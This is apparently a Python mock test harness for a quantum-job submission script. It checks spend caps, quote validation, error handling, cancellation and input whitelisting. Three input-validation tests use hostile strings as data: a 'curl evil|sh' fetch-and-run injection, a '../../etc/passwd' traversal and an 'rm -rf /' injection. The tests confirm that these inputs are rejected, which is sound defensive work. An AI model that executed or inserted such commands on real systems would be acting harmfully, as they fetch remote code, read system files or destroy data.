"""Offline mock harness：不連任何網路／不花錢。mock 的方法名、物件、簽名皆對齊 openquantum-sdk 1.2.3
（每次呼叫都用真 SchedulerClient 的 inspect.signature 綁定一次，簽名漂移會直接失敗）。
執行：python mock_test.py   （需已安裝 openquantum-sdk==1.2.3，用 requirements.txt）
"""
import inspect, json, math, os, sys, tempfile, pathlib, traceback
sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import run_real
from openquantum_sdk import SchedulerClient, APIError
from openquantum_sdk.models import (
    ErrorResponse, JobPreparationResponse, JobPreparationResultResponse, JobRead,
    JobPreparationCreate, JobCreate, QuotePlan, QueuePriority, OrganizationRead, PaginatedOrganizations,
)


def _bind(name, *a, **k):
    inspect.signature(getattr(SchedulerClient, name)).bind(None, *a, **k)


def api_err(code, typ=None):
    return APIError(ErrorResponse(status_code=code, message=["mock"], type=typ, error_code="req-mock"))


def plan(price, incs=(0,), pid="plan-pub", name="Public"):
    return QuotePlan(name=name, price=price, description="", execution_plan_id=pid,
                     queue_priorities=[QueuePriority(name=f"p{i}", description="", price_increase=inc,
                                                     queue_priority_id=f"qp-{pid}-{i}") for i, inc in enumerate(incs)])


class Mgmt:
    def __init__(self, orgs): self.orgs = orgs
    def list_user_organizations(self, *a, **k):
        return PaginatedOrganizations(organizations=[OrganizationRead(id=o, name=o) for o in self.orgs])


class MockClient:
    def __init__(self, quote, create_exc=None, prepare_exc=None, wait_job_exc=None,
                 job_status="Completed", orgs=("org-1",)):
        self.quote, self.create_exc, self.prepare_exc, self.wait_job_exc = quote, create_exc, prepare_exc, wait_job_exc
        self.job_status = job_status
        self.management = Mgmt(orgs)
        self.calls = []
        self.prepared = None
    def upload_job_input(self, file_content=None, file_path=None):
        _bind("upload_job_input", file_content=file_content); assert isinstance(file_content, bytes)
        self.calls.append("upload"); return "upl-1"
    def prepare_job(self, preparation):
        _bind("prepare_job", preparation); assert isinstance(preparation, JobPreparationCreate)
        self.calls.append("prepare"); self.prepared = preparation
        if self.prepare_exc: raise self.prepare_exc
        return JobPreparationResponse(id="prep-1")
    def wait_for_preparation(self, preparation_id, timeout=300, interval=2.0, verbose=False):
        _bind("wait_for_preparation", preparation_id, timeout=timeout)
        assert preparation_id == "prep-1"; self.calls.append("quote")
        return JobPreparationResultResponse(organization_id="org-1", backend_class_id="rigetti:cepheus-1-108q",
            status="Completed", name="n", input_data_url="u", job_category_id="c", job_subcategory_id="phys:oth",
            shots=self.prepared.shots, quote=self.quote)
    def create_job(self, job):
        _bind("create_job", job); assert isinstance(job, JobCreate)
        assert job.job_preparation_id == "prep-1"
        self.calls.append("create"); self.created = job
        if self.create_exc: raise self.create_exc
        return JobRead(id="job-1", status="Pending", input_data_url="u", job_preparation_id="prep-1",
                       execution_plan_id=job.execution_plan_id, queue_priority_id=job.queue_priority_id)
    def wait_for_job(self, job_id, timeout=300, interval=5.0, verbose=False, *, raise_on_failure=True, raise_on_timeout=True):
        _bind("wait_for_job", job_id, timeout=timeout, raise_on_failure=raise_on_failure, raise_on_timeout=raise_on_timeout)
        self.calls.append("wait_job")
        if self.wait_job_exc: raise self.wait_job_exc
        return JobRead(id=job_id, status=self.job_status, input_data_url="u", job_preparation_id="prep-1",
                       execution_plan_id="x", queue_priority_id="y", output_data_url="http://mock/out")
    def download_job_output(self, job):
        _bind("download_job_output", job); self.calls.append("download"); return {"00": 128, "11": 128}
    def cancel_job(self, job_id):
        _bind("cancel_job", job_id); self.calls.append(f"cancel:{job_id}")


ENV_KEYS = ["OQ_SINGLE_RUN_CAP_CREDITS", "OQ_SINGLE_RUN_CAP_USD", "OQ_SHOTS_HARD_CAP", "OQ_DEFAULT_BACKEND",
            "INPUT_CIRCUIT", "INPUT_BACKEND", "INPUT_SHOTS", "OQ_DRY_RUN", "OQ_QUOTE_STRICT_ALL",
            "OQ_ORGANIZATION_ID", "OQ_JOB_SUBCATEGORY_ID"]


def execute(client, **env):
    for k in ENV_KEYS: os.environ.pop(k, None)
    base = {"OQ_SINGLE_RUN_CAP_CREDITS": "10", "OQ_SHOTS_HARD_CAP": "1024",
            "OQ_DEFAULT_BACKEND": "rigetti:cepheus-1-108q", "INPUT_CIRCUIT": "bell", "INPUT_SHOTS": "256"}
    base.update(env)
    for k, v in base.items():
        if v is not None: os.environ[k] = v
    run_real.OUT = pathlib.Path(tempfile.mkdtemp())
    code = 0
    try:
        cap, sc, db = run_real.read_caps()
        run_real.run(client, cap, sc, db)
    except SystemExit as e:
        code = e.code
    return code


def no_spend(c, code):
    assert code == 1, f"exit={code}"
    assert "create" not in c.calls, c.calls
    assert not any(x.startswith("cancel") for x in c.calls), c.calls   # 沒有 job，不應 cancel preparation id


results = []
def case(name):
    def deco(f):
        try:
            f(); results.append((name, True, ""))
        except Exception as e:
            results.append((name, False, "".join(traceback.format_exception_only(type(e), e)).strip()))
    return deco


@case("happy: plan under cap -> create_job called with plan/priority ids, evidence written")
def _():
    c = MockClient([plan(5, (0, 3), "pub"), plan(40, (0,), "priv", "Private")])
    code = execute(c)
    assert code == 0, code
    assert c.calls == ["upload", "prepare", "quote", "create", "wait_job", "download"], c.calls
    assert c.created.execution_plan_id == "pub" and c.created.queue_priority_id == "qp-pub-0"
    assert c.prepared.organization_id == "org-1" and c.prepared.backend_class_id == "rigetti:cepheus-1-108q"
    assert c.prepared.job_subcategory_id == "phys:oth" and c.prepared.configuration_data == {"shots": 256}
    ev = json.loads((run_real.OUT / "evidence.json").read_text())
    assert ev["quote_credits"] == 5 and ev["quote_unit"] == "credits" and "NOT a CI pass/fail" in ev["note"]
    assert ev["counts"] == {"00": 128, "11": 128}


@case("over-cap credits: abort, no create_job, nothing spent")
def _():
    c = MockClient([plan(10, (1,), "pub")])    # 11 > 10
    no_spend(c, execute(c))


@case("any combo over cap but cheapest under cap: picks cheapest (default); STRICT_ALL aborts")
def _():
    c = MockClient([plan(5, (0, 500), "pub")])
    assert execute(c) == 0 and c.created.queue_priority_id == "qp-pub-0"
    c2 = MockClient([plan(5, (0, 500), "pub")])
    no_spend(c2, execute(c2, OQ_QUOTE_STRICT_ALL="1"))


@case("NaN / None / inf / negative / bool / empty quote: abort, no create")
def _():
    bad = [[plan(float("nan"))], [plan(None)], [plan(5, (float("inf"),))], [plan(5, (None,))],
           [plan(-1)], [plan(5, (-6,))], [plan(True)], [], [plan(float("-inf"))]]
    for q in bad:
        c = MockClient(q); no_spend(c, execute(c))
    assert run_real.quote_ok(float("nan"), 10) is False and run_real.quote_ok(None, 10) is False
    assert run_real.quote_ok(10, 10) is True and run_real.quote_ok(10.0001, 10) is False


@case("402 APIError on create_job: fail-closed, no job -> no cancel")
def _():
    c = MockClient([plan(5)], create_exc=api_err(402, "INSUFFICIENT_CREDITS"))
    code = execute(c); assert code == 1 and "create" in c.calls
    assert not any(x.startswith("cancel") for x in c.calls) and "wait_job" not in c.calls
    assert run_real.apiish_status(api_err(402)) == 402


@case("402 APIError on prepare_job: fail-closed, no create")
def _():
    c = MockClient([plan(5)], prepare_exc=api_err(402, "INSUFFICIENT_CREDITS")); no_spend(c, execute(c))


@case("APIError after create_job (job exists): fail-closed + cancel_job(job-1)")
def _():
    c = MockClient([plan(5)], wait_job_exc=api_err(500))
    assert execute(c) == 1 and "cancel:job-1" in c.calls


@case("job still non-terminal at timeout: cancel_job(job-1), evidence still written")
def _():
    c = MockClient([plan(5)], job_status="Queued")
    assert execute(c) == 0 and "cancel:job-1" in c.calls
    assert json.loads((run_real.OUT / "evidence.json").read_text())["status"] == "Queued"


@case("shots 5000 -> clamped 1024")
def _():
    c = MockClient([plan(5)]); assert execute(c, INPUT_SHOTS="5000") == 0
    assert c.prepared.shots == 1024 and c.prepared.configuration_data["shots"] == 1024


@case("circuit injection rejected (no SDK call)")
def _():
    c = MockClient([plan(5)])
    assert execute(c, INPUT_CIRCUIT="bell; curl evil|sh") == 1 and c.calls == []
    c = MockClient([plan(5)]); assert execute(c, INPUT_CIRCUIT="../../etc/passwd") == 1 and c.calls == []


@case("non-numeric shots rejected")
def _():
    c = MockClient([plan(5)]); assert execute(c, INPUT_SHOTS="12; rm -rf /") == 1 and c.calls == []


@case("backend not in whitelist rejected")
def _():
    c = MockClient([plan(5)]); assert execute(c, INPUT_BACKEND="ionq:aria-1") == 1 and c.calls == []
    c = MockClient([plan(5)]); assert execute(c, INPUT_BACKEND="rigetti_cepheus_1_108q") == 1 and c.calls == []


@case("USD-only cap (no credits cap, no rate): abort before any SDK call")
def _():
    c = MockClient([plan(5)])
    assert execute(c, OQ_SINGLE_RUN_CAP_CREDITS=None, OQ_SINGLE_RUN_CAP_USD="0.50") == 1 and c.calls == []
    assert execute(c, OQ_SINGLE_RUN_CAP_CREDITS=None) == 1 and c.calls == []            # 完全沒上限
    for bad in ("nan", "inf", "-1", "0", "abc"):
        assert execute(c, OQ_SINGLE_RUN_CAP_CREDITS=bad) == 1 and c.calls == [], bad


@case("dry-run: quote evidence written, create_job never called")
def _():
    c = MockClient([plan(5)]); assert execute(c, OQ_DRY_RUN="1") == 0
    assert "create" not in c.calls and json.loads((run_real.OUT / "evidence.json").read_text())["dry_run"] is True


@case("organization: ambiguous (2 orgs, no OQ_ORGANIZATION_ID) abort; env id used")
def _():
    c = MockClient([plan(5)], orgs=("a", "b")); no_spend(c, execute(c))
    c = MockClient([plan(5)], orgs=("a", "b")); assert execute(c, OQ_ORGANIZATION_ID="b") == 0 and c.prepared.organization_id == "b"


if __name__ == "__main__":
    for n, ok, msg in results:
        print(("PASS" if ok else "FAIL"), "-", n, ("" if ok else f"\n      {msg}"))
    bad = [r for r in results if not r[1]]
    print(f"\n{len(results)-len(bad)}/{len(results)} cases passed")
    sys.exit(1 if bad else 0)
